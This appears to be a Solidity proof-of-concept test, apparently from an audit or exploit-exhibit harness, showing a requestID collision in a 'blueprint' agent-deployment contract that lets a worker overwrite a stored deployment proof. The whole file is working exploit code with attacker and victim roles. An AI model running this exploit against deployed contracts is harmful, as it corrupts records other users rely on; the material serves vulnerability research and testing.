// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L14_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    bytes32 internal constant PROJECT_ID = bytes32(uint256(1));
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "server";
    string internal constant PROOF1 = "proof1";
    string internal constant PROOF2 = "proof2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(USER);
        _attacker(WORKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(USER);
        bytes32 requestID1 = blueprint.createAgentWithToken(
            PROJECT_ID, PROPOSAL, WORKER, SERVER, address(mockToken)
        );

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PROJECT_ID, requestID1, PROOF1);
        assertEq(blueprint.getDeploymentProof(requestID1), PROOF1, "proof1 not stored");

        // Reset the project's requestDeploymentID so a second deployment request can be attempted.
        blueprint.upgradeProject(PROJECT_ID);

        vm.prank(USER);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeCall(
                blueprint.createAgentWithToken,
                (PROJECT_ID, PROPOSAL, WORKER, SERVER, address(mockToken))
            )
        );
        assertTrue(ok, "second createAgent failed (no collision possible)");
        bytes32 requestID2 = abi.decode(ret, (bytes32));
        assertEq(requestID2, requestID1, "requestID did not collide");

        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PROJECT_ID, requestID2, PROOF2);
        assertEq(blueprint.getDeploymentProof(requestID1), PROOF2, "proof not overwritten");
    }
}
